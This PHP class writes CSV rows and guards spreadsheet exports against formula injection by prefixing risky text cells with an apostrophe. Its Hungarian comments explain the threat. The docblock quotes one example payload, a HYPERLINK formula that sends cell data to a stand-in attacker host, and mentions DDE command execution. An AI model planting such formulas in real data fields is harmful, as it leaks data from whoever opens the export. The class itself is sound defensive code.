<?php

namespace App\Support;

/**
 * CSV-sor írása táblázatkezelőben (Excel, LibreOffice) való megnyitásra,
 * CSV/formula injection (OWASP: "CSV Injection") elleni védelemmel.
 *
 * Probléma: ha egy cella értéke =, +, -, @ (vagy tabulátor / kocsivissza)
 * karakterrel kezdődik, a táblázatkezelő képletként értelmezi. A személyek
 * neve, címe stb. a hitelesítés nélküli önkiszolgáló regisztrációból is
 * jöhet, így egy támadó pl. =HYPERLINK("https://tamado.example/?d="&A2;"x")
 * nevet adhatna meg, ami az exportot megnyitó munkatárs gépén fut le
 * (adatkiszivárogtatás, rosszabb esetben DDE-n keresztüli parancsfuttatás).
 *
 * Megoldás (OWASP ajánlás): az ilyen karakterrel kezdődő szöveges cellák elé
 * egy aposztrófot (') teszünk, így a táblázatkezelő szövegként jeleníti meg.
 * Számokat (int/float) és tisztán numerikus szövegeket (telefonszám) nem
 * módosítunk, mert azokban nem lehet függvényhívás.
 */
final class CsvWriter
{
    public const DELIMITER = ';';

    private const DANGEROUS_PREFIXES = ['=', '+', '-', '@', "\t", "\r"];

    /**
     * @param  resource  $handle
     * @param  array<int, mixed>  $fields
     */
    public static function writeRow($handle, array $fields): void
    {
        fputcsv($handle, array_map(self::sanitize(...), $fields), self::DELIMITER);
    }

    public static function sanitize(mixed $value): mixed
    {
        if (! is_string($value) || $value === '') {
            return $value;
        }

        // Vezető szóközök mögé rejtett képlet (" =1+1") ellen is: az Excel
        // egyes verziói a bevezető szóközt figyelmen kívül hagyják.
        $trimmed = ltrim($value, " \u{00A0}");

        // Csak számjegyekből, szóközből, zárójelből és + - . / jelekből álló
        // érték (pl. "+36 30 123 4567" telefonszám, "-3" különbség) nem
        // tartalmazhat függvényhívást vagy hivatkozást, így ártalmatlan — ezt
        // nem módosítjuk, hogy a telefonszámok olvashatók maradjanak.
        if (preg_match('/^[+\-]?[0-9][0-9\s().\/+\-]*$/', $trimmed) === 1) {
            return $value;
        }

        if ($trimmed !== '' && in_array($trimmed[0], self::DANGEROUS_PREFIXES, true)) {
            return "'".$value;
        }

        return $value;
    }
}
